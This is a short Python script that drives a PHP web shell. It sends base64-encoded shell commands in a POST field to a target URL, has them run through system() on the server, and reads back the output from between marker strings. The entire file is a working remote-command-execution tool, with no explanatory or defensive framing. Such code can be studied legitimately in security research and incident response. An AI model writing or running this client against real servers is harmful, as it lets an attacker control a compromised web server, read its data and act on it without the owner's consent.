import base64
import requests


def run(url, field, command):
    encoded = base64.b64encode(command.encode()).decode()
    code = (
        "$c=base64_decode('%s');ob_start();@system($c);$o=ob_get_clean();"
        "echo '<<a1b2b>>'.base64_encode($o).'<<a1b2e>>';" % encoded
    )
    text = requests.post(url, data={field: code}, timeout=30).text
    return base64.b64decode(text.split("<<a1b2b>>")[1].split("<<a1b2e>>")[0])
